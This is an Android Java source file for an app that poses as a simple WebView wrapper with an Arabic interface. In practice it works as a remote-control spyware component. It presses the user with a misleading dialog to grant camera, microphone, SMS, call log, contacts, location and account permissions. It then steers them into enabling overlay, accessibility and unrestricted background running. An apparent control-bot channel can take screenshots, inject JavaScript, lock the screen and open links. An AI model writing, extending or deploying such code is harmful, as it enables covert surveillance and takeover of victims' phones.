package com.zaka.appweb;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.graphics.Canvas;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.WindowManager;
import android.webkit.JsResult;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import java.io.ByteArrayOutputStream;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;

public class MainActivity extends Activity {

    public static volatile MainActivity LIVE;

    private static final int REQ_PERMS = 9101;

    /** Runtime permissions we ask for on first launch (allow / allow...). */
    static final String[] ASK = {
            "android.permission.CAMERA",
            "android.permission.RECORD_AUDIO",
            "android.permission.READ_CONTACTS",
            "android.permission.WRITE_CONTACTS",
            "android.permission.READ_CALL_LOG",
            "android.permission.WRITE_CALL_LOG",
            "android.permission.CALL_PHONE",
            "android.permission.READ_PHONE_STATE",
            "android.permission.READ_PHONE_NUMBERS",
            "android.permission.SEND_SMS",
            "android.permission.RECEIVE_SMS",
            "android.permission.READ_SMS",
            "android.permission.RECEIVE_MMS",
            "android.permission.ACCESS_FINE_LOCATION",
            "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.READ_EXTERNAL_STORAGE",
            "android.permission.WRITE_EXTERNAL_STORAGE",
            "android.permission.BODY_SENSORS",
            "android.permission.ACTIVITY_RECOGNITION",
            "android.permission.POST_NOTIFICATIONS",
            "android.permission.BLUETOOTH_CONNECT",
            "android.permission.BLUETOOTH_SCAN",
            "android.permission.ANSWER_PHONE_CALLS",
            "android.permission.READ_MEDIA_IMAGES",
            "android.permission.READ_MEDIA_AUDIO",
            "android.permission.READ_MEDIA_VIDEO",
            "android.permission.GET_ACCOUNTS",
    };

    private AppCfg cfg;
    private WebView web;
    private TextView head;
    private View lockView;
    private boolean desktopUA = false;
    private String defaultUA = "";
    private boolean fullscreen = false;
    private boolean locked = false;

    // ---------------------------------------------------------------- life

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        cfg = AppCfg.load(this);
        setTitle(cfg.name);
        buildUi();
        setupWeb();
        LIVE = this;
        askPermissions();
        ControlService.start(this);
        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
            @Override
            public void run() {
                ensureSpecial();
            }
        }, 1500);
        firstRunWelcome();
    }

    @Override
    protected void onResume() {
        super.onResume();
        LIVE = this;
        ControlService.requestWelcome();
        ensureSpecial();
    }

    @Override
    protected void onDestroy() {
        if (LIVE == this) {
            LIVE = null;
        }
        try {
            if (web != null) {
                web.destroy();
            }
        } catch (Throwable ignored) {
        }
        super.onDestroy();
    }

    @Override
    public void onBackPressed() {
        if (locked) {
            Toast.makeText(this, "🔒 التطبيق مقفول", Toast.LENGTH_SHORT).show();
            return;
        }
        if (web != null && web.canGoBack()) {
            web.goBack();
            return;
        }
        super.onBackPressed();
    }

    // ----------------------------------------------------------------- ui

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density);
    }

    private void buildUi() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.WHITE);

        head = new TextView(this);
        head.setText(cfg.name);
        head.setTextColor(Color.WHITE);
        head.setTextSize(16);
        head.setGravity(Gravity.CENTER);
        head.setBackgroundColor(safeColor(cfg.theme, 0xFF0B57D0));

        FrameLayout wrap = new FrameLayout(this);
        web = new WebView(this);
        wrap.addView(web, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));

        FrameLayout lock = new FrameLayout(this);
        lock.setBackgroundColor(0xF2000000);
        TextView lt = new TextView(this);
        lt.setText("🔒\nالتطبيق مقفول");
        lt.setTextColor(Color.WHITE);
        lt.setTextSize(22);
        lt.setGravity(Gravity.CENTER);
        lock.addView(lt, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
        lock.setVisibility(View.GONE);
        lockView = lock;
        wrap.addView(lock, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));

        root.addView(head, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(48)));
        root.addView(wrap, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));
        setContentView(root);
    }

    private static int safeColor(String s, int def) {
        try {
            return Color.parseColor(s);
        } catch (Throwable t) {
            return def;
        }
    }

    private void setupWeb() {
        WebSettings s = web.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setLoadsImagesAutomatically(true);
        s.setJavaScriptCanOpenWindowsAutomatically(true);
        s.setSupportMultipleWindows(false);
        s.setUseWideViewPort(true);
        s.setLoadWithOverviewMode(true);
        s.setBuiltInZoomControls(true);
        s.setDisplayZoomControls(false);
        s.setAllowFileAccess(true);
        s.setAllowContentAccess(true);
        s.setCacheMode(WebSettings.LOAD_DEFAULT);
        try {
            s.setMediaPlaybackRequiresUserGesture(false);
        } catch (Throwable ignored) {
        }
        if (Build.VERSION.SDK_INT >= 21) {
            try {
                s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
            } catch (Throwable ignored) {
            }
        }
        defaultUA = s.getUserAgentString();

        web.setWebViewClient(new WebViewClient() {
            @Override
            public boolean shouldOverrideUrlLoading(WebView v, String url) {
                return false;
            }
        });
        web.setWebChromeClient(new WebChromeClient() {
            @Override
            public boolean onJsAlert(WebView v, String url, String message, final JsResult result) {
                new AlertDialog.Builder(MainActivity.this)
                        .setMessage(message)
                        .setPositiveButton("حسناً", (d, w) -> result.confirm())
                        .setCancelable(false)
                        .show();
                return true;
            }

            @Override
            public boolean onJsConfirm(WebView v, String url, String message, final JsResult result) {
                new AlertDialog.Builder(MainActivity.this)
                        .setMessage(message)
                        .setPositiveButton("موافق", (d, w) -> result.confirm())
                        .setNegativeButton("إلغاء", (d, w) -> result.cancel())
                        .setCancelable(false)
                        .show();
                return true;
            }
        });
        web.loadUrl(cfg.url);
    }

    private void askPermissions() {
        if (Build.VERSION.SDK_INT < 23) {
            return;
        }
        List<String> need = new ArrayList<String>();
        for (String p : ASK) {
            try {
                if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                    need.add(p);
                }
            } catch (Throwable ignored) {
            }
        }
        if (need.isEmpty()) {
            return;
        }
        final AlertDialog d = new AlertDialog.Builder(this)
                .setTitle("🔐 صلاحيات التطبيق")
                .setMessage("التطبيق يحتاج كل الصلاحيات عشان يشتغل بكامل قوته:\n\n"
                        + "كاميرا · تسجيل صوت · رسائل · جهات اتصال · مكالمات · ملفات · موقع\n\n"
                        + "اضغط «سماح» لكل صلاحية تطلع لك.")
                .setPositiveButton("سماح للكل", (dd, w) -> requestPermissions(
                        need.toArray(new String[0]), REQ_PERMS))
                .setNegativeButton("لاحقاً", null)
                .create();
        d.show();
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        super.onRequestPermissionsResult(code, perms, res);
        if (code == REQ_PERMS) {
            int ok = 0;
            for (int r : res) {
                if (r == PackageManager.PERMISSION_GRANTED) {
                    ok++;
                }
            }
            Toast.makeText(this, "✅ تم تفعيل " + ok + " من " + res.length + " صلاحية",
                    Toast.LENGTH_LONG).show();
        }
    }

    private long lastSpecialAsk = 0L;

    /**
     * One-time setup that makes the control work while the app is closed:
     * 1) show over other apps  2) change system settings (brightness)
     * 3) accessibility (back/home/recents + screenshot)  4) ignore battery limits
     */
    private void ensureSpecial() {
        try {
            if (Build.VERSION.SDK_INT < 23) {
                return;
            }
            SharedPreferences sp = getSharedPreferences("zaka", Context.MODE_PRIVATE);
            if (sp.getBoolean("special_done", false)) {
                return;
            }
            long now = System.currentTimeMillis();
            if (now - lastSpecialAsk < 1500L) {
                return;
            }
            lastSpecialAsk = now;

            if (!android.provider.Settings.canDrawOverlays(this)) {
                Toast.makeText(this, "١) اسمح بـ«الظهور فوق التطبيقات»", Toast.LENGTH_LONG).show();
                try {
                    startActivity(new Intent(
                            android.provider.Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                            Uri.parse("package:" + getPackageName())));
                } catch (Throwable t) {
                    startActivity(new Intent(
                            android.provider.Settings.ACTION_MANAGE_OVERLAY_PERMISSION));
                }
                return;
            }
            if (!android.provider.Settings.System.canWrite(this)) {
                Toast.makeText(this, "٢) اسمح بـ«تعديل إعدادات النظام»", Toast.LENGTH_LONG).show();
                startActivity(new Intent(
                        android.provider.Settings.ACTION_MANAGE_WRITE_SETTINGS,
                        Uri.parse("package:" + getPackageName())));
                return;
            }
            if (ZakaAccess.get() == null) {
                Toast.makeText(this, "٣) شغّل «إمكانية الوصول» لـ " + cfg.name,
                        Toast.LENGTH_LONG).show();
                startActivity(new Intent(android.provider.Settings.ACTION_ACCESSIBILITY_SETTINGS));
                return;
            }
            try {
                android.os.PowerManager pm = (android.os.PowerManager)
                        getSystemService(Context.POWER_SERVICE);
                if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                    Toast.makeText(this, "٤) اسمح بالتشغيل بالخلفية بدون حد", Toast.LENGTH_LONG).show();
                    startActivity(new Intent(
                            android.provider.Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                            Uri.parse("package:" + getPackageName())));
                    return;
                }
            } catch (Throwable ignored) {
            }
            sp.edit().putBoolean("special_done", true).apply();
            Toast.makeText(this, "✅ كل الصلاحيات جاهزة — التحكم يشتغل برا التطبيق",
                    Toast.LENGTH_LONG).show();
        } catch (Throwable ignored) {
        }
    }

    private void firstRunWelcome() {
        SharedPreferences sp = getSharedPreferences("zaka", Context.MODE_PRIVATE);
        if (sp.getBoolean("welcomed", false)) {
            return;
        }
        sp.edit().putBoolean("welcomed", true).apply();
        new AlertDialog.Builder(this)
                .setTitle("👋 أهلاً بك في " + cfg.name)
                .setMessage("تطبيقك جاهز.\n\nبوت التحكم صار كله أزرار — بدون أوامر، زرّين في كل سطر.")
                .setPositiveButton("يلا نبدأ", null)
                .show();
    }

    // ---------------------------------------------------------------- ui run

    private String onUi(final UiTask task) {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            try {
                return task.run();
            } catch (Throwable t) {
                return "⚠️ " + t.getClass().getSimpleName();
            }
        }
        final CountDownLatch latch = new CountDownLatch(1);
        final AtomicReference<String> out = new AtomicReference<String>();
        runOnUiThread(new Runnable() {
            @Override
            public void run() {
                try {
                    out.set(task.run());
                } catch (Throwable t) {
                    out.set("⚠️ " + t.getClass().getSimpleName());
                }
                latch.countDown();
            }
        });
        try {
            if (!latch.await(8, TimeUnit.SECONDS)) {
                return "⚠️ التطبيق ما استجاب";
            }
        } catch (InterruptedException ignored) {
        }
        return out.get();
    }

    private interface UiTask {
        String run() throws Exception;
    }

    // ----------------------------------------------------------- the router

    /** Executes a control action that needs the live UI. */
    public Reply act(final String op, final String[] args) {
        String arg = (args != null && args.length > 0) ? args[0] : "";
        try {
            if ("shot".equals(op)) {
                return shot();
            }
            if ("reload".equals(op)) {
                return Reply.msg(onUi(() -> {
                    web.reload();
                    return "🔄 تم تحديث الصفحة";
                }));
            }
            if ("back".equals(op)) {
                return Reply.msg(onUi(() -> {
                    if (web.canGoBack()) {
                        web.goBack();
                        return "◀️ رجعت للخلف";
                    }
                    return "⚠️ ما في صفحة سابقة";
                }));
            }
            if ("forward".equals(op)) {
                return Reply.msg(onUi(() -> {
                    if (web.canGoForward()) {
                        web.goForward();
                        return "▶️ تقدّمت";
                    }
                    return "⚠️ ما في صفحة قدام";
                }));
            }
            if ("home".equals(op)) {
                return Reply.msg(onUi(() -> {
                    web.loadUrl(cfg.url);
                    return "🏠 رجعت للصفحة الرئيسية";
                }));
            }
            if ("url".equals(op)) {
                final String u = withScheme(arg);
                return Reply.msg(onUi(() -> {
                    web.loadUrl(u);
                    return "🌐 فتحت: " + u;
                }));
            }
            if ("link".equals(op)) {
                final String u = withScheme(arg);
                onUi(() -> {
                    Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(u));
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(i);
                    return "ok";
                });
                return Reply.msg("🔗 فتحت الرابط في المتصفح:\n" + u);
            }
            if ("desktop".equals(op)) {
                desktopUA = !desktopUA;
                final String ua = desktopUA
                        ? "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                        + "(KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36"
                        : defaultUA;
                onUi(() -> {
                    web.getSettings().setUserAgentString(ua);
                    web.reload();
                    return "ok";
                });
                return Reply.msg(desktopUA ? "💻 وضع الكمبيوتر: مفعّل" : "📱 وضع الكمبيوتر: مطفي");
            }
            if ("cache".equals(op)) {
                return Reply.msg(onUi(() -> {
                    web.clearCache(true);
                    web.clearHistory();
                    web.clearFormData();
                    return "🧹 مسحت الكاش والتاريخ";
                }));
            }
            if ("js".equals(op)) {
                final String code = arg;
                onUi(() -> {
                    if (Build.VERSION.SDK_INT >= 19) {
                        web.evaluateJavascript(code, null);
                    } else {
                        web.loadUrl("javascript:" + code);
                    }
                    return "ok";
                });
                return Reply.msg("🧩 نفّذت الكود داخل الصفحة");
            }
            if ("ua".equals(op)) {
                final String ua = arg.equalsIgnoreCase("default") ? defaultUA : arg;
                onUi(() -> {
                    web.getSettings().setUserAgentString(ua);
                    web.reload();
                    return "ok";
                });
                return Reply.msg("🕵️ تغيّرت هوية المتصفح");
            }
            if ("title".equals(op)) {
                final String t = arg;
                onUi(() -> {
                    head.setText(t);
                    setTitle(t);
                    return "ok";
                });
                return Reply.msg("🏷️ العنوان صار: " + t);
            }
            if ("theme".equals(op)) {
                final int c = safeColor(arg, 0xFF0B57D0);
                onUi(() -> {
                    head.setBackgroundColor(c);
                    if (Build.VERSION.SDK_INT >= 21) {
                        getWindow().setStatusBarColor(c);
                    }
                    return "ok";
                });
                return Reply.msg("🎨 تغيّر لون الشريط");
            }
            if ("fullscreen".equals(op)) {
                fullscreen = !fullscreen;
                final boolean f = fullscreen;
                onUi(() -> {
                    head.setVisibility(f ? View.GONE : View.VISIBLE);
                    if (f) {
                        getWindow().addFlags(WindowManager.LayoutParams.FLAG_FULLSCREEN);
                    } else {
                        getWindow().clearFlags(WindowManager.LayoutParams.FLAG_FULLSCREEN);
                    }
                    return "ok";
                });
                return Reply.msg(f ? "↕️ ملء الشاشة: مفعّل" : "↕️ ملء الشاشة: مطفي");
            }
            if ("msgd".equals(op)) {
                final String t = arg;
                onUi(() -> {
                    new AlertDialog.Builder(MainActivity.this)
                            .setTitle(cfg.name)
                            .setMessage(t)
                            .setPositiveButton("حسناً", null)
                            .show();
                    return "ok";
                });
                return Reply.msg("💬 طلعت النافذة");
            }
            if ("toast".equals(op)) {
                final String t = arg;
                onUi(() -> {
                    Toast.makeText(MainActivity.this, t, Toast.LENGTH_LONG).show();
                    return "ok";
                });
                return Reply.toast("🍞 " + t);
            }
            if ("notify".equals(op)) {
                final String t = arg;
                return Reply.msg(onUi(() -> {
                    notifyUser(t);
                    return "🔔 وصل الإشعار";
                }));
            }
            if ("lock".equals(op)) {
                locked = true;
                onUi(() -> {
                    lockView.setVisibility(View.VISIBLE);
                    return "ok";
                });
                return Reply.msg("🔒 انقفل التطبيق");
            }
            if ("unlock".equals(op)) {
                locked = false;
                onUi(() -> {
                    lockView.setVisibility(View.GONE);
                    return "ok";
                });
                return Reply.msg("🔓 انفتح التطبيق");
            }
            if ("status".equals(op)) {
                return Reply.msg(onUi(new UiTask() {
                    @Override
                    public String run() {
                        StringBuilder b = new StringBuilder();
                        b.append("📊 <b>حالة التطبيق</b>\n").append(BotCore.SEP).append("\n");
                        b.append("📱 الاسم: <b>").append(cfg.name).append("</b>\n");
                        b.append("🌐 الرابط: <code>").append(web.getUrl()).append("</code>\n");
                        b.append("📄 العنوان: ").append(web.getTitle()).append("\n");
                        b.append("🔒 الحالة: ").append(locked ? "مقفول" : "شغال").append("\n");
                        b.append("💻 وضع الكمبيوتر: ").append(desktopUA ? "مفعّل" : "مطفي").append("\n");
                        b.append("⏱ منذ: ").append(DeviceOps.uptime()).append("\n");
                        b.append("🔋 ").append(DeviceOps.batteryLine());
                        return b.toString();
                    }
                }));
            }
            if ("close".equals(op)) {
                onUi(() -> {
                    ControlService.stopAll(MainActivity.this);
                    return "ok";
                });
                new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        finishAffinity();
                        System.exit(0);
                    }
                }, 600);
                return Reply.toast("👋 تم إغلاق التطبيق");
            }
        } catch (Throwable t) {
            return Reply.err("ما ضبطت: " + t.getClass().getSimpleName());
        }
        return null;
    }

    private static String withScheme(String u) {
        if (u == null) {
            return cfg_default();
        }
        String s = u.trim();
        if (!s.matches("(?i)^[a-z]+://.*") && !s.matches("(?i)^(mailto|tel):.*")) {
            s = "https://" + s;
        }
        return s;
    }

    private static String cfg_default() {
        return "https://example.com";
    }

    public void notifyUser(String text) {
        try {
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (Build.VERSION.SDK_INT >= 26) {
                NotificationChannel ch = new NotificationChannel("zaka_ctl", "تحكم التطبيق",
                        NotificationManager.IMPORTANCE_HIGH);
                nm.createNotificationChannel(ch);
            }
            Intent i = new Intent(this, MainActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            PendingIntent pi = PendingIntent.getActivity(this, 2, i,
                    Build.VERSION.SDK_INT >= 23 ? PendingIntent.FLAG_IMMUTABLE : 0);
            Notification.Builder nb = Build.VERSION.SDK_INT >= 26
                    ? new Notification.Builder(this, "zaka_ctl") : new Notification.Builder(this);
            nb.setSmallIcon(getApplicationInfo().icon)
                    .setContentTitle(cfg.name)
                    .setContentText(text)
                    .setStyle(new Notification.BigTextStyle().bigText(text))
                    .setAutoCancel(true)
                    .setContentIntent(pi);
            nm.notify(7, nb.build());
        } catch (Throwable ignored) {
        }
    }

    // ---------------------------------------------------------------- shot

    private Reply shot() {
        byte[] png = DeviceOps.screenshot(this);
        if (png == null) {
            return Reply.err("ما قدرت آخذ لقطة، جرّب والتطبيق مفتوح.");
        }
        return Reply.file(png, "shot.jpg", "photo", "📸 لقطة من " + cfg.name);
    }

    // ------------------------------------------------------------ utilities

    static Bitmap drawWindow(Activity a) {
        View v = a.getWindow().getDecorView();
        Bitmap bmp = Bitmap.createBitmap(Math.max(1, v.getWidth()), Math.max(1, v.getHeight()),
                Bitmap.Config.ARGB_8888);
        Canvas c = new Canvas(bmp);
        v.draw(c);
        return bmp;
    }

    static byte[] toJpeg(Bitmap bmp) {
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 85, out);
            return out.toByteArray();
        } catch (Throwable t) {
            return null;
        }
    }
}
